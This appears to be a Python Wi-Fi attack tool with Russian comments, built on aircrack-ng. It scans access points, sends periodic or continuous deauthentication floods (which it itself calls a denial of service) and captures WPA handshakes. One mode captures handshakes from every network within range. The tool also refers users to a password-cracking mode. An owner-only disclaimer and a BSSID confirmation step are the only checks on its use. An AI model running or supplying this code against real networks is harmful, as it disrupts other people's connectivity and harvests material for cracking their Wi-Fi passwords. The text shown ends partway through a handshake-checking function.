#!/usr/bin/env nix-shell
#! nix-shell -i python3 -p python3 aircrack-ng iw iproute2 hashcat hcxtools
# -*- coding: utf-8 -*-
"""Аудит СОБСТВЕННЫХ Wi-Fi сетей: сканер точек, слушатель, deauth-тесты, ловля рукопожатий.

Использовать только на точках, которыми вы владеете. Deauth чужих сетей незаконен.
Сети с PMF (802.11w) deauth-кадры не принимают.
"""

import argparse
import hashlib
import csv
import os
import re
import select
import shutil
import signal
import struct
import subprocess
import sys
import tempfile
import termios
import time
import tty
from collections import deque
from pathlib import Path

PINK = "\x1b[38;5;218m"
BOLD = "\x1b[1m"
DIM = "\x1b[2m"
GREEN = "\x1b[38;5;114m"
YELLOW = "\x1b[38;5;222m"
RED = "\x1b[38;5;203m"
RESET = "\x1b[0m"

EAPOL_LLC = b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"
PCAP_MAGICS = {
    b"\xd4\xc3\xb2\xa1": "<",
    b"\xa1\xb2\xc3\xd4": ">",
    b"\x4d\x3c\xb2\xa1": "<",
    b"\xa1\xb2\x3c\x4d": ">",
}


def run(cmd, timeout=30):
    return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    
def spawn(cmd):
    return subprocess.Popen(
        cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        stdin=subprocess.DEVNULL, start_new_session=True,
    )


def stop_proc(proc):
    if proc is None or proc.poll() is not None:
        return
    try:
        os.killpg(proc.pid, signal.SIGTERM)
        proc.wait(timeout=5)
    except (ProcessLookupError, subprocess.TimeoutExpired):
        try:
            os.killpg(proc.pid, signal.SIGKILL)
        except ProcessLookupError:
            pass
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            pass


class RawKeys:
    """cbreak на весь интерактивный цикл: иначе одиночные нажатия тонут
    в каноническом буфере терминала (ловятся только повторы при зажатии)."""

    def __init__(self):
        self.fd = sys.stdin.fileno()
        self.old = None

    def __enter__(self):
        self.old = termios.tcgetattr(self.fd)
        tty.setcbreak(self.fd)
        return self

    def __exit__(self, *exc):
        if self.old is not None:
            termios.tcsetattr(self.fd, termios.TCSANOW, self.old)


def getkey(timeout=1.0):
    fd = sys.stdin.fileno()
    r, _, _ = select.select([fd], [], [], timeout)
    if r:
        return os.read(fd, 32).decode("utf-8", errors="replace")[:1]
    return None


def ask(text, default=None):
    fd = sys.stdin.fileno()
    old = termios.tcgetattr(fd)
    mode = old[:]
    mode[3] |= termios.ICANON | termios.ECHO
    termios.tcsetattr(fd, termios.TCSANOW, mode)
    try:
        suffix = f" [{default}]" if default is not None else ""
        val = input(f"{PINK}{text}{suffix}:{RESET} ").strip()
    finally:
        termios.tcsetattr(fd, termios.TCSANOW, old)
    return val if val else (default if default is not None else "")


def clear():
    sys.stdout.write("\x1b[H\x1b[2J")
    sys.stdout.flush()


def mac_str(raw):
    return ":".join(f"{b:02x}" for b in raw)


def sanitize(name):
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", name)[:40] or "net"


# ---------------- интерфейсы / монитор-режим ----------------

def iface_type(name, base="/sys/class/net"):
    try:
        return int((Path(base) / name / "type").read_text().strip())
    except (OSError, ValueError):
        return None


def detect_wireless(base="/sys/class/net"):
    """Все Wi-Fi радио: managed-интерфейсы и оставшиеся мониторы, дедуп по phy."""
    by_phy = {}
    for p in sorted(Path(base).iterdir()):
        wireless = (p / "wireless").exists()
        monitor = iface_type(p.name, base) == 803 and (p / "phy80211").exists()
        if not (wireless or monitor):
            continue
        try:
            phy = str((p / "phy80211").resolve())
        except OSError:
            phy = p.name
        if phy not in by_phy or (wireless and not by_phy[phy][1]):
            by_phy[phy] = (p.name, wireless)
    return [name for name, _ in by_phy.values()]


def find_monitor(base):
    mons = [p.name for p in Path("/sys/class/net").iterdir() if iface_type(p.name) == 803]
    if base in mons:
        return base
    try:
        base_phy = (Path("/sys/class/net") / base / "phy80211").resolve()
    except OSError:
        base_phy = None
    for m in mons:
        if m.startswith(base):
            return m
        if base_phy is not None:
            try:
                if (Path("/sys/class/net") / m / "phy80211").resolve() == base_phy:
                    return m
            except OSError:
                pass
    return None


def phy_bands(iface):
    bands = set()
    info = run(["iw", "dev", iface, "info"])
    m = re.search(r"wiphy (\d+)", info.stdout)
    if not m:
        return bands
    phy = run(["iw", "phy", f"phy{m.group(1)}", "info"])
    if re.search(r"\* 24\d\d MHz", phy.stdout):
        bands.add("2.4")
    if re.search(r"\* 5\d\d\d MHz", phy.stdout):
        bands.add("5")
    return bands


class Ctx:
    def __init__(self, iface, outdir):
        self.iface = iface
        self.mon = None
        self.outdir = Path(outdir)
        self.nm_unmanaged = False
        self.bands = set()
        self.children = []

    def track(self, proc):
        self.children.append(proc)
        return proc

    def untrack(self, proc):
        if proc in self.children:
            self.children.remove(proc)


def kill_iface_supplicant(iface, proc_base="/proc"):
    """Убить только wpa_supplicant этого интерфейса; глобальный демон NM и провод не трогаем."""
    for p in Path(proc_base).iterdir():
        if not p.name.isdigit():
            continue
        try:
            args = (p / "cmdline").read_bytes().split(b"\0")
        except OSError:
            continue
        if not args or b"wpa_supplicant" not in args[0]:
            continue
        if any(a in (iface.encode(), b"-i" + iface.encode()) for a in args[1:]):
            try:
                os.kill(int(p.name), signal.SIGTERM)
            except (ProcessLookupError, PermissionError):
                pass


def setup_monitor(ctx):
    if shutil.which("nmcli"):
        run(["nmcli", "device", "disconnect", ctx.iface])
        r = run(["nmcli", "device", "set", ctx.iface, "managed", "no"])
        ctx.nm_unmanaged = r.returncode == 0
        if ctx.nm_unmanaged:
            print(f"{DIM}NetworkManager отпустил {ctx.iface} (провод не затронут).{RESET}")
    kill_iface_supplicant(ctx.iface)
    existing = find_monitor(ctx.iface)
    if existing:
        ctx.mon = existing
        print(f"{DIM}Монитор-интерфейс уже есть: {ctx.mon}{RESET}")
        return
    for attempt in range(2):
        r = run(["airmon-ng", "start", ctx.iface], timeout=60)
        ctx.mon = find_monitor(ctx.iface)
        if ctx.mon:
            break
        if attempt == 0:
            time.sleep(1.0)
    if not ctx.mon:
        sys.stderr.write(r.stdout + r.stderr + "\n")
        raise RuntimeError("не удалось поднять монитор-режим (airmon-ng start)")
    print(f"{DIM}Монитор-режим: {ctx.mon}{RESET}")


def setup_monitors(ctxs):
    ready = []
    for ctx in ctxs:
        try:
            setup_monitor(ctx)
            ready.append(ctx)
        except RuntimeError as e:
            print(f"{YELLOW}{ctx.iface}: {e} — пропускаю этот адаптер.{RESET}")
    if not ready:
        raise RuntimeError("ни один адаптер не удалось перевести в монитор-режим")
    return ready


def cleanup(ctx):
    for proc in list(ctx.children):
        stop_proc(proc)
    ctx.children.clear()
    if ctx.mon:
        run(["airmon-ng", "stop", ctx.mon], timeout=60)
        ctx.mon = None
    if ctx.nm_unmanaged and shutil.which("nmcli"):
        run(["nmcli", "device", "set", ctx.iface, "managed", "yes"])
        ctx.nm_unmanaged = False


# ---------------- airodump ----------------


def start_airodump(ctx, prefix, band=None, bssid=None, channel=None):
    cmd = ["airodump-ng", "--background", "1",
           "--write-interval", "1", "--output-format", "csv,pcap",
           "-w", str(prefix)]
    if band and band != "both":
        cmd += ["--band", "bg" if band == "2.4" else "a"]
    if bssid:
        cmd += ["--bssid", bssid]
    if channel:
        cmd += ["--channel", str(channel)]
    cmd.append(ctx.mon)
    return ctx.track(spawn(cmd))


def parse_ap_csv(path):
    try:
        text = Path(path).read_text(errors="replace")
    except OSError:
        return []
    aps = []
    header = None
    for row in csv.reader(text.splitlines()):
        if not row or not any(cell.strip() for cell in row):
            if header is not None:
                break
            continue
        cells = [c.strip() for c in row]
        if header is None:
            if cells[0] == "BSSID":
                header = {name: i for i, name in enumerate(cells)}
            continue
        try:
            aps.append({
                "bssid": cells[header["BSSID"]],
                "essid": cells[header["ESSID"]],
                "channel": int(cells[header["channel"]]),
                "power": int(cells[header["Power"]]),
                "privacy": cells[header["Privacy"]],
                "cipher": cells[header["Cipher"]],
                "auth": cells[header["Authentication"]],
            })
        except (KeyError, IndexError, ValueError):
            continue
    return aps


def parse_station_pairs(path):
    """{MAC станции: BSSID точки} из секции Station MAC одного CSV."""
    try:
        text = Path(path).read_text(errors="replace")
    except OSError:
        return {}
    pairs = {}
    header = None
    for row in csv.reader(text.splitlines()):
        if not row or not any(cell.strip() for cell in row):
            continue
        cells = [c.strip() for c in row]
        if header is None:
            if cells[0] == "Station MAC":
                header = {name: i for i, name in enumerate(cells)}
            continue
        try:
            station = cells[header["Station MAC"]]
            bssid = cells[header["BSSID"]]
        except (KeyError, IndexError):
            continue
        if re.fullmatch(r"[0-9A-Fa-f:]{17}", bssid):
            pairs[station] = bssid
    return pairs


def parse_clients_csv(path):
    counts = {}
    for bssid in parse_station_pairs(path).values():
        counts[bssid] = counts.get(bssid, 0) + 1
    return counts


def merge_aps(paths):
    """Точки со всех адаптеров: один BSSID — одна запись с лучшим сигналом."""
    best = {}
    for path in paths:
        for ap in parse_ap_csv(path):
            cur = best.get(ap["bssid"])
            if cur is None or (ap["power"] != -1
                               and (cur["power"] == -1 or ap["power"] > cur["power"])):
                best[ap["bssid"]] = ap
    return list(best.values())


def merge_clients(paths):
    """Клиенты со всех адаптеров, дедуп по MAC станции (один клиент — один счёт)."""
    stations = {}
    for path in paths:
        stations.update(parse_station_pairs(path))
    counts = {}
    for bssid in stations.values():
        counts[bssid] = counts.get(bssid, 0) + 1
    return counts


def band_channels(band):
    ch24 = list(range(1, 14))
    ch5 = [36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112, 116, 120,
           124, 128, 132, 136, 140, 144, 149, 153, 157, 161, 165]
    if band == "2.4":
        return ch24
    if band == "5":
        return ch5
    return ch24 + ch5


def channel_weights(aps, clients):
    weights = {}
    for ap in aps:
        weights[ap["channel"]] = weights.get(ap["channel"], 0) + clients.get(ap["bssid"], 0) + 1
    return weights


DISCOVERY = "discovery"


def with_discovery(weights):
    if not weights:
        return {}
    out = dict(weights)
    out[DISCOVERY] = max(1, sum(weights.values()) // 9)
    return out


class WeightedScheduler:
    """Взвешенное эфирное время: smooth weighted round-robin по каналам."""

    def __init__(self, dwell=0.5):
        self.dwell = dwell
        self.weights = {}
        self._current = {}
        self.visits = {}

    def set_weights(self, weights):
        self.weights = dict(weights)
        self._current = {ch: self._current.get(ch, 0) for ch in self.weights}

    def drop(self, ch):
        self.weights.pop(ch, None)
        self._current.pop(ch, None)

    def next_channel(self, exclude=(), allowed=None):
        """exclude — каналы, занятые другими интерфейсами; allowed — каналы его радио."""
        if not self.weights:
            return None
        exclude = set(exclude)
        candidates = [ch for ch in self.weights
                      if ch not in exclude
                      and (allowed is None or ch == DISCOVERY or ch in allowed)]
        if not candidates:
            return None
        total = sum(self.weights[ch] for ch in candidates)
        best = max(candidates, key=lambda ch: self._current[ch] + self.weights[ch])
        for ch in candidates:
            self._current[ch] += self.weights[ch]
        self._current[best] -= total
        self.visits[best] = self.visits.get(best, 0) + 1
        return best


def apply_filters(aps, args):
    out = []
    for ap in aps:
        if args.bssid and not ap["bssid"].lower().startswith(args.bssid.lower()):
            continue
        if args.channel and ap["channel"] != args.channel:
            continue
        if args.essid and args.essid.lower() not in ap["essid"].lower():
            continue
        if args.min_power is not None:
            if ap["power"] == -1 or ap["power"] < args.min_power:
                continue
        if args.band == "2.4" and ap["channel"] > 14:
            continue
        if args.band == "5" and ap["channel"] <= 14:
            continue
        out.append(ap)
    out.sort(key=lambda a: (a["power"] == -1, -a["power"]))
    return out


def band_of(channel):
    return "2.4" if channel <= 14 else "5"


def render_table(aps, args, mon):
    width = shutil.get_terminal_size((100, 24)).columns
    clear()
    filt = []
    if args.bssid:
        filt.append(f"bssid~{args.bssid}")
    if args.channel:
        filt.append(f"канал={args.channel}")
    if args.essid:
        filt.append(f"имя~{args.essid}")
    if args.min_power is not None:
        filt.append(f"сигнал≥{args.min_power} dBm")
    filt.append(f"диапазон={args.band}")
    print(f"{BOLD}{PINK} Wi-Fi сканер [{mon}] {RESET} {DIM}{'  '.join(filt)}{RESET}")
    print(f"{DIM} {'№':>3}  {'BSSID':17}  {'CH':>3}  {'ГГц':4}  {'PWR':>5}  {'ENC':10}  ESSID{RESET}")
    essid_w = max(10, width - 55)
    for i, ap in enumerate(aps, 1):
        essid = ap["essid"] or "<hidden>"
        pwr = ap["power"] if ap["power"] != -1 else "?"
        color = GREEN if isinstance(pwr, int) and pwr >= -60 else (YELLOW if isinstance(pwr, int) and pwr >= -75 else DIM)
        print(f" {i:>3}  {ap['bssid']:17}  {ap['channel']:>3}  {band_of(ap['channel']):4}  "
              f"{color}{str(pwr):>5}{RESET}  {ap['privacy'][:10]:10}  {essid[:essid_w]}")
    print(f"\n{PINK}p{RESET} — выбрать точку   {PINK}q{RESET} — выход   "
          f"{DIM}(точки: {len(aps)}, обновление 1 с){RESET}")


# ---------------- разбор .cap: EAPOL ----------------

class CapWatcher:
    """Инкрементально читает pcap (radiotap) и считает EAPOL-кадры по BSSID."""

    def __init__(self, path):
        self.path = Path(path)
        self.off = 0
        self.buf = b""
        self.endian = None
        self.linktype = None
        self.counts = {}

    def poll(self):
        try:
            size = self.path.stat().st_size
            if size < self.off:
                self.off, self.buf, self.endian, self.linktype = 0, b"", None, None
            with open(self.path, "rb") as f:
                f.seek(self.off + len(self.buf))
                data = f.read()
        except OSError:
            return {}
        if not data:
            return {}
        self.buf += data
        events = {}
        pos = 0
        if self.endian is None:
            if len(self.buf) < 24:
                return {}
            magic = self.buf[:4]
            if magic not in PCAP_MAGICS:
                self.buf = b""
                self.off += len(data)
                return {}
            self.endian = PCAP_MAGICS[magic]
            self.linktype = struct.unpack_from(self.endian + "I", self.buf, 20)[0]
            pos = 24
        while True:
            if len(self.buf) - pos < 16:
                break
            incl_len = struct.unpack_from(self.endian + "I", self.buf, pos + 8)[0]
            if incl_len > 1_000_000:
                pos = len(self.buf)
                break
            if len(self.buf) - pos - 16 < incl_len:
                break
            pkt = self.buf[pos + 16: pos + 16 + incl_len]
            pos += 16 + incl_len
            bssid = self._eapol_bssid(pkt)
            if bssid:
                self.counts[bssid] = self.counts.get(bssid, 0) + 1
                events[bssid] = self.counts[bssid]
        self.off += pos
        self.buf = self.buf[pos:]
        return events

    def _eapol_bssid(self, pkt):
        if self.linktype == 127:  # radiotap
            if len(pkt) < 4:
                return None
            rt_len = struct.unpack_from("<H", pkt, 2)[0]
            frame = pkt[rt_len:]
        elif self.linktype == 105:  # чистый 802.11 — так пишут некоторые драйверы
            frame = pkt
        else:
            return None
        if len(frame) < 24 or EAPOL_LLC not in frame:
            return None
        fc0, fc1 = frame[0], frame[1]
        if (fc0 >> 2) & 3 != 2:
            return None
        to_ds, from_ds = fc1 & 1, fc1 & 2
        if to_ds and from_ds:
            return None
        if to_ds:
            raw = frame[4:10]
        elif from_ds:
            raw = frame[10:16]
        else:
            raw = frame[16:22]
        return mac_str(raw)


def handshake_note(count):
    if count >= 4:
        return f"{GREEN}рукопожатие поймано (EAPOL x{count}){RESET}"
    if count >= 2:
        return f"{YELLOW}вероятное рукопожатие (EAPOL x{count}){RESET}"
    return f"{DIM}EAPOL x{count}{RESET}"


def handshake_alerts(counts, alerted, names):
    fresh = []
    for bssid, count in counts.items():
        level = 2 if count >= 4 else 1 if count >= 2 else 0
        if level > alerted.get(bssid, 0):
            alerted[bssid] = level
            kind = "ПОЛНОЕ рукопожатие" if level == 2 else "вероятное рукопожатие"
            fresh.append((names.get(bssid) or "<hidden>", bssid, kind, count))
    return fresh


def render_alert(last_alert, now, alert_until):
    if last_alert and now < alert_until:
        name, bssid, kind, count = last_alert
        print(f"{BOLD}{GREEN}★★★ {kind}: {name} ({bssid}) — EAPOL x{count} ★★★{RESET}\n")


# ---------------- действия с точкой ----------------

def listener_action(ctx, ap, deauth_interval=None, continuous=False):
    prefix = ctx.outdir / f"{sanitize(ap['essid'] or 'hidden')}_{ap['bssid'].replace(':', '')}_{int(time.time())}"
    dump = start_airodump(ctx, prefix, bssid=ap["bssid"], channel=ap["channel"])
    watcher = CapWatcher(str(prefix) + "-01.cap")
    aireplay = None
    bursts = 0
    next_deauth = time.time()
    events = deque(maxlen=5)
    started = time.time()
    names = {ap["bssid"].lower(): ap["essid"]}
    alerted, last_alert, alert_until = {}, None, 0.0
    try:
        if continuous:
            r = run(["iw", "dev", ctx.mon, "set", "channel", str(ap["channel"])])
            if r.returncode != 0:
                print(f"{YELLOW}iw set channel: {r.stderr.strip()}{RESET}")
            aireplay = ctx.track(spawn(["aireplay-ng", "--deauth", "0", "-a", ap["bssid"], ctx.mon]))
        while True:
            now = time.time()
            for bssid, count in watcher.poll().items():
                events.append(f"{time.strftime('%H:%M:%S')} {bssid} {handshake_note(count)}")
            for name, bssid, kind, count in handshake_alerts(watcher.counts, alerted, names):
                last_alert = (name, bssid, kind, count)
                alert_until = now + 10
                sys.stdout.write("\a")
                events.append(f"{time.strftime('%H:%M:%S')} {GREEN}{kind}: {name} ({bssid}){RESET}")
            if deauth_interval and now >= next_deauth:
                r = run(["aireplay-ng", "--deauth", "5", "-a", ap["bssid"], ctx.mon], timeout=30)
                bursts += 1
                ok = r.returncode == 0
                events.append(f"{time.strftime('%H:%M:%S')} deauth-пачка #{bursts} "
                              + (f"{GREEN}ok{RESET}" if ok else f"{RED}ошибка{RESET}"))
                next_deauth = now + deauth_interval
            clear()
            render_alert(last_alert, now, alert_until)
            mode = ("НЕПРЕРЫВНЫЙ deauth (DoS своей точки)" if continuous
                    else f"deauth каждые {deauth_interval} с" if deauth_interval
                    else "пассивный слушатель")
            print(f"{BOLD}{PINK} ● {ap['essid'] or '<hidden>'} ({ap['bssid']}){RESET}  канал {ap['channel']}")
            print(f" Режим: {mode}")
            print(f" Файл: {prefix}-01.cap   Время: {int(now - started)} с")
            total = sum(watcher.counts.values())
            print(f" EAPOL-кадров: {total}  " + (handshake_note(total) if total else f"{DIM}ждём рукопожатие…{RESET}"))
            if deauth_interval:
                print(f" Deauth-пачек отправлено: {bursts}")
            if events:
                print(f"\n{DIM}События:{RESET}")
                for e in events:
                    print("  " + e)
            print(f"\n{PINK}Ctrl+C{RESET} — остановить и вернуться в сканер")
            getkey(1.0)
    except KeyboardInterrupt:
        pass
    finally:
        stop_proc(aireplay)
        ctx.untrack(aireplay)
        stop_proc(dump)
        ctx.untrack(dump)
    total = sum(watcher.counts.values())
    print(f"\n{GREEN}Запись сохранена:{RESET} {prefix}-01.cap  (EAPOL-кадров: {total})")
    if total:
        print(f"{DIM}Проверка: ./wifi_audit.py --check {prefix}-01.cap{RESET}")
        print(f"{DIM}Подбор:   ./wifi_audit.py --crack {prefix}-01.cap{RESET}")
    time.sleep(1.5)


def action_menu(ctx, ap):
    print(f"\n{BOLD}Точка: {ap['essid'] or '<hidden>'} ({ap['bssid']}), канал {ap['channel']}{RESET}")
    print("  1 — Слушатель (запись .cap + детект рукопожатий)")
    print("  2 — Слушатель + deauth каждые m секунд")
    print(f"  {RED}3 — Полный обрыв (непрерывный deauth) — ТОЛЬКО СВОЯ ТОЧКА{RESET}")
    print("  0 — Назад")
    choice = ask("Действие", "0")
    if choice == "1":
        listener_action(ctx, ap)
    elif choice == "2":
        m = ask("Интервал deauth, секунд", "10")
        try:
            m = max(1, int(m))
        except ValueError:
            m = 10
        listener_action(ctx, ap, deauth_interval=m)
    elif choice == "3":
        print(f"\n{RED}{BOLD}ВНИМАНИЕ: непрерывный deauth = отказ в обслуживании точки.{RESET}")
        print(f"{RED}Допустимо ТОЛЬКО для собственной точки. Сети с PMF (802.11w) не затронутся.{RESET}")
        confirm = ask(f"Введите BSSID точки ({ap['bssid']}) для подтверждения")
        if confirm.lower() == ap["bssid"].lower():
            listener_action(ctx, ap, continuous=True)
        else:
            print(f"{YELLOW}Не совпало — отменено.{RESET}")
            time.sleep(1)


# ---------------- режимы ----------------

def scan_mode(ctx, args):
    tmpdir = tempfile.mkdtemp(prefix="wifi_scan_")
    prefix = os.path.join(tmpdir, "scan")
    dump = start_airodump(ctx, prefix, band=args.band)
    aps = []
    try:
        with RawKeys():
            while True:
                aps = apply_filters(parse_ap_csv(prefix + "-01.csv"), args)
                render_table(aps, args, ctx.mon)
                key = getkey(1.0)
                if key == "q":
                    return
                if key == "p":
                    num = ask("Номер точки")
                    try:
                        ap = aps[int(num) - 1]
                    except (ValueError, IndexError):
                        continue
                    stop_proc(dump)
                    ctx.untrack(dump)
                    try:
                        action_menu(ctx, ap)
                    finally:
                        dump = start_airodump(ctx, prefix, band=args.band)
    except KeyboardInterrupt:
        pass
    finally:
        stop_proc(dump)
        ctx.untrack(dump)
        shutil.rmtree(tmpdir, ignore_errors=True)


class Listener:
    """Один адаптер в режиме capture: свой дамп, watcher и текущий канал."""

    def __init__(self, ctx, prefix, band, channel, dwell):
        self.ctx = ctx
        self.prefix = prefix
        self.dump = start_airodump(ctx, prefix, band=band, channel=channel)
        self.watcher = CapWatcher(str(prefix) + "-01.cap")
        self.channel = channel
        self.next_hop = time.time() + dwell
        self.dwell_until = 0.0
        self.on_discovery = False
        self.hop_proc = None
        self.hop_target = None
        self.hop_disc = False
        self.hop_started = 0.0


def capture_all_mode(ctxs, args):
    multi = len(ctxs) > 1
    uniform = args.uniform and not multi
    events = deque(maxlen=8)
    if args.uniform and multi:
        events.append(f"{YELLOW}--uniform работает только с одним адаптером — взвешенный режим.{RESET}")
    ts = int(time.time())
    sched = WeightedScheduler(dwell=args.dwell)
    sweep = band_channels(args.band)
    bootstrap = {ch: 1 for ch in sweep}
    disc_idx = 0
    allowed = [{ch for ch in sweep if band_of(ch) in ctx.bands} if ctx.bands else None
               for ctx in ctxs]
    if not uniform:
        sched.set_weights(bootstrap)
    listeners = []
    for i, ctx in enumerate(ctxs):
        prefix = ctx.outdir / (f"all_{ts}_{sanitize(ctx.iface)}" if multi else f"all_{ts}")
        ch = None if uniform else sched.next_channel(
            exclude=[l.channel for l in listeners], allowed=allowed[i])
        listeners.append(Listener(ctx, prefix, args.band, ch, args.dwell))
    started = time.time()
    next_render = 0.0
    aps, clients, weights = [], {}, {}
    names = {}
    alerted, last_alert, alert_until = {}, None, 0.0
    try:
        with RawKeys():
            while True:
                now = time.time()
                counts, fresh = {}, set()
                for l in listeners:
                    new = l.watcher.poll()
                    fresh.update(new)
                    if new and not uniform:
                        l.dwell_until = max(l.dwell_until, now + 3.0)
                    for bssid, c in l.watcher.counts.items():
                        counts[bssid] = counts.get(bssid, 0) + c
                for bssid in sorted(fresh):
                    events.append(f"{time.strftime('%H:%M:%S')} {bssid} {handshake_note(counts[bssid])}")
                for name, bssid, kind, count in handshake_alerts(counts, alerted, names):
                    last_alert = (name, bssid, kind, count)
                    alert_until = now + 10
                    sys.stdout.write("\a")
                    events.append(f"{time.strftime('%H:%M:%S')} {GREEN}{kind}: {name} ({bssid}){RESET}")
                if not uniform:
                    for i, l in enumerate(listeners):
                        # iw выполняется асинхронно: цикл не блокируется и клавиши не ждут
                        if l.hop_proc is not None:
                            rc = l.hop_proc.poll()
                            if rc is None:
                                if now - l.hop_started <= 5.0:
                                    continue
                                stop_proc(l.hop_proc)
                                rc = -1
                            l.hop_proc = None
                            if rc == 0:
                                l.channel = l.hop_target
                                l.on_discovery = l.hop_disc
                                l.next_hop = now + args.dwell
                            else:
                                if not l.hop_disc:
                                    sched.drop(l.hop_target)
                                l.next_hop = now + 0.2
                            l.hop_target = None
                            continue
                        if now < l.next_hop or now < l.dwell_until:
                            continue
                        occupied = set()
                        for j, o in enumerate(listeners):
                            if j == i:
                                continue
                            if o.channel is not None:
                                occupied.add(o.channel)
                            if o.hop_target is not None:
                                occupied.add(o.hop_target)
                        ch = sched.next_channel(exclude=occupied, allowed=allowed[i])
                        if ch is None:
                            sched.set_weights(bootstrap)
                            ch = sched.next_channel(exclude=occupied, allowed=allowed[i])
                        if ch is None:
                            l.next_hop = now + 0.2
                            continue
                        disc = ch == DISCOVERY
                        if disc:
                            target = None
                            for _ in range(len(sweep)):
                                disc_idx = (disc_idx + 1) % len(sweep)
                                cand = sweep[disc_idx]
                                if cand not in occupied and (allowed[i] is None or cand in allowed[i]):
                                    target = cand
                                    break
                            if target is None:
                                l.next_hop = now + 0.2
                                continue
                        else:
                            target = ch
                        if target == l.channel:
                            l.on_discovery = disc
                            l.next_hop = now + args.dwell
                            continue
                        l.hop_target = target
                        l.hop_disc = disc
                        l.hop_started = now
                        l.hop_proc = spawn(["iw", "dev", l.ctx.mon, "set", "channel", str(target)])
                if now >= next_render:
                    csvs = [str(l.prefix) + "-01.csv" for l in listeners]
                    aps = merge_aps(csvs)
                    clients = merge_clients(csvs)
                    names = {a["bssid"].lower(): a["essid"] for a in aps}
                    if not uniform:
                        weights = with_discovery(channel_weights(aps, clients))
                        sched.set_weights(weights or bootstrap)
                    clear()
                    render_alert(last_alert, now, alert_until)
                    print(f"{BOLD}{PINK} ● Запись всех рукопожатий вокруг{RESET}  диапазон={args.band}  "
                          f"{int(time.time() - started)} с"
                          + (f"  адаптеров: {len(listeners)}" if multi else ""))
                    for l in listeners:
                        print(f" Файл: {l.prefix}-01.cap")
                    print(f" Точек видно: {len(aps)}   Клиентов: {sum(clients.values())}   С EAPOL: {len(counts)}")
                    if uniform:
                        print(f"{DIM} Равномерные прыжки по каналам (--uniform): часть рукопожатий пропускается.{RESET}")
                    else:
                        total_w = sum(weights.values()) or 1
                        for l in listeners:
                            listening = (f"{GREEN}дослушиваем рукопожатие{RESET}" if now < l.dwell_until
                                         else f"{DIM}стоянка {args.dwell} с{RESET}")
                            disc_mark = f" {PINK}(разведка){RESET}" if l.on_discovery else ""
                            label = f"{l.ctx.mon}: " if multi else ""
                            ch_txt = (f"{l.channel} → {l.hop_target}" if l.hop_proc is not None
                                      else str(l.channel))
                            print(f" {label}Канал: {BOLD}{ch_txt}{RESET}{disc_mark}   {listening}")
                        print(f" {DIM}время делится по числу клиентов (+1 за точку)"
                              + (", каналы адаптеров не пересекаются" if multi else "") + f"{RESET}")
                        known = [c for c in weights if c != DISCOVERY]
                        for ch in sorted(known, key=lambda c: weights[c], reverse=True)[:8]:
                            ch_aps = [a for a in aps if a["channel"] == ch]
                            n_cl = sum(clients.get(a["bssid"], 0) for a in ch_aps)
                            here = [l.ctx.mon for l in listeners if l.channel == ch and not l.on_discovery]
                            mark = f" {PINK}← {', '.join(here)}{RESET}" if here else ""
                            print(f"  канал {ch:>3}: точек {len(ch_aps)}, клиентов {n_cl}, "
                                  f"время {weights[ch] * 100 // total_w}%, визитов {sched.visits.get(ch, 0)}{mark}")
                        if DISCOVERY in weights:
                            print(f"  {PINK}разведка новых точек{RESET}: время {weights[DISCOVERY] * 100 // total_w}%, "
                                  f"канал {sweep[disc_idx]} ({disc_idx + 1}/{len(sweep)}), "
                                  f"визитов {sched.visits.get(DISCOVERY, 0)}")
                    print()
                    rows = sorted(counts.items(), key=lambda kv: kv[1], reverse=True)
                    for bssid, count in rows[:20]:
                        print(f"  {bssid}  {(names.get(bssid) or '<hidden>')[:30]:30}  {handshake_note(count)}")
                    if events:
                        print(f"\n{DIM}События:{RESET}")
                        for e in events:
                            print("  " + e)
                    print(f"\n{PINK}q{RESET} или {PINK}Ctrl+C{RESET} — выход")
                    next_render = now + 1.0
                key = getkey(0.05)
                if key == "q":
                    return
    except KeyboardInterrupt:
        pass
    finally:
        for l in listeners:
            stop_proc(l.hop_proc)
            stop_proc(l.dump)
            l.ctx.untrack(l.dump)
    print(f"\n{GREEN}Записи сохранены:{RESET}")
    for l in listeners:
        print(f"  {l.prefix}-01.cap")
    caps = " ".join(str(l.prefix) + "-01.cap" for l in listeners)
    print(f"{DIM}Подбор пароля: ./wifi_audit.py --crack {caps}{RESET}")
    time.sleep(1.5)


# ---------------- проверка .cap ----------------

def parse_aircrack_handshakes(text):
    nets = []
    for line in text.splitlines():
        m = re.match(r"\s*\d+\s+([0-9A-Fa-f:]{17})\s+(.*?)\s\s+(WPA.*)$", line)
        if not m:
            continue
        bssid, essid, enc = m.groups()
        h = re.search(r"(\d+)\s+handshakes?", enc)
        nets.append({
            "bssid": bssid.upper(),
            "essid": essid.strip(),
            "handshakes": int(h.group(1)) if h else 0,
            "pmkid": "PMKID" in enc,
        })
    return nets


def check_cap(path):
    p = Path(path)
    if not p.is_file():
        print(f"{RED}Файл не найден: {p}{RESET}")
        return 2
    watcher = CapWatcher(p)
    while watcher.poll():
        pass
    print(f"{BOLD}{PINK}Проверка рукопожатий: {p}{RESET}\n")
    try:
        r = subprocess.run(["aircrack-ng", str(p)], capture_output=True, text=True,
                           stdin=subprocess.DEVNULL, timeout=120)
        nets = parse_aircrack_handshakes(r.stdout + r.stderr)
    except (OSError, subprocess.TimeoutExpired):
        nets = []
    if nets:
        print(f" {'BSSID':17}  {'ESSID':24}  {'Рукопожатий':11}  EAPOL-кадров")
        for n in nets:
            eapol = watcher.counts.get(n["bssid"].lower(), 0)
            mark = f"{GREEN}есть{RESET}" if n["handshakes"] else f"{DIM}нет{RESET}"
            extra = f" {YELLOW}+PMKID{RESET}" if n["pmkid"] else ""
            print(f" {n['bssid']:17}  {n['essid'][:24]:24}  {mark} ({n['handshakes']}){extra}  {eapol}")
        found = any(n["handshakes"] or n["pmkid"] for n in nets)
    else:
        print(f"{YELLOW}aircrack-ng не выдал список сетей — оценка по EAPOL-кадрам:{RESET}")
        for bssid, count in sorted(watcher.counts.items(), key=lambda kv: kv[1], reverse=True):
            print(f" {bssid}  {handshake_note(count)}")
        found = any(c >= 2 for c in watcher.counts.values())
        if not watcher.counts:
            print(f"{DIM}EAPOL-кадров не найдено.{RESET}")
    print()
    if found:
        print(f"{GREEN}{BOLD}Рукопожатия ЕСТЬ — файл пригоден для подбора (./wifi_audit.py --crack {p}).{RESET}")
        return 0
